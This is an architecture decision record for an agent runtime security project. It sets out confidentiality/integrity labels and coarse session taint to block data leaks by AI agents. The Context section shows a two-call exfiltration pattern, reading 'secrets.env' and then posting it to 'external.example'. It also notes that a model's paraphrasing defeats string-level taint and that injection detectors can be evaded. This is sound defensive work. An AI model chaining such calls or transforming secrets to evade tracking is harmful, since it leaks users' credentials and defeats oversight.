# ADR 004: Two-Dimensional Security Labels and Coarse Session Taint First

Title: ADR 004: Two-Dimensional Security Labels and Coarse Session Taint First

Document ID: ADR-004

Version: 1.0

Status: Accepted

Original Author:
Yasar Mulani

Decision Owner:
Yasar Mulani

Developed By:
Yasar Mulani

Contributors:
None

Reviewers:
None

Created: 2026-11-23

Last Updated: 2026-11-23

Project:
Agent Runtime Security (ARS)

Copyright:
Copyright (c) 2026-Present Yasar Mulani

License:
Apache-2.0

---

## Status

Accepted

## Context

Per-call authorisation cannot stop multi-step exfiltration. An agent may be allowed to call `read_file("secrets.env")` and allowed to call `http_post("external.example", body)`. Each call passes on its own; together they leak the secret.

Preventing this requires tracking where data came from across calls. The difficulty is that data passes through the language model between calls. The model can copy, summarise, paraphrase, encode or translate it. Labels attached to strings do not survive that transformation, so per-value taint tracking through an LLM cannot be made sound.

Two separate properties also matter:

- **Confidentiality**: secret data must not reach a less confidential destination.
- **Integrity**: untrusted data (a fetched web page, an inbound email) must not be treated as an instruction or authorisation.

## Problem

ARS needs a label model and a tracking granularity that:

- Covers both confidentiality and integrity.
- Gives a guarantee that holds even when the model transforms data.
- Is simple enough to implement correctly and explain in a threat model.

## Decision

### Label model

A label is a pair `(confidentiality, integrity)`:

```text
Confidentiality: PUBLIC < INTERNAL < SECRET     (join takes the maximum)
Integrity:       UNTRUSTED < TRUSTED             (join takes the minimum)
```

`join` is the least upper bound. `BOTTOM = PUBLIC/TRUSTED`, `TOP = SECRET/UNTRUSTED`. Data labelled `a` may flow into a sink labelled `b` only if `a.confidentiality <= b.confidentiality` and `a.integrity >= b.integrity`. The lattice laws (commutativity, associativity, idempotence, identity and absorption) are checked by property-based tests.

### Unknown origin is TOP

`ToolOutput.label` defaults to `TOP`. An executor that forgets to label its output produces the most restrictive data. Unknown origin is never treated as safe.

### Coarse session taint first

In v0.1 the session ledger tracks one label per session: the join of every label that has entered the agent's context. Once SECRET data has been read, every outbound call from that session is evaluated as carrying SECRET data, regardless of what the agent claims to be sending.

This is deliberately conservative. It is sound with respect to model transformation: paraphrasing a secret does not lower the session label.

## Layering

| Layer | Phase | Guarantee |
| --- | --- | --- |
| Coarse session taint | v0.1 | Sound, conservative. The security guarantee. |
| Data handles (`ref://...`) | v0.2 | The agent receives a reference instead of a sensitive value and never sees the raw data, so it cannot paraphrase it. Restores usefulness without weakening soundness. |
| Canary detection on egress | v0.1 | Detection only. Catches verbatim leaks in tests. Not a security boundary. |

## Rejected Alternatives

### Per-string taint tracking through the model

Rejected because the model can transform data in ways no string-level tracker can follow. Claiming this would overstate the guarantee.

### Single confidentiality dimension

Rejected because integrity is what stops indirect prompt injection from authorising actions. The two dimensions fail independently and need independent tracking.

### Content classifiers as the primary control

Rejected because secret and injection detectors can be evaded. They may provide extra signals but are not a boundary.

## Consequences

### Benefits

- The egress guarantee holds even against a model that has been fully manipulated.
- The threat model can state precisely what is and is not guaranteed.
- The usefulness cost of coarse taint is measurable, and the handle layer's improvement on it becomes a reported result.

### Tradeoffs

- Coarse taint will block legitimate outbound calls in sessions that have touched secret data. This is expected and will be measured as the false-block rate in Phase 3.
- Labels on static sources (which files are SECRET) must be configured correctly. A mislabelled source is outside what the gateway can detect.

## Future Considerations

- Per-handle provenance in v0.2.
- Label declassification by explicit, audited human approval.
- Additional confidentiality levels or compartments if the evaluation shows a need.
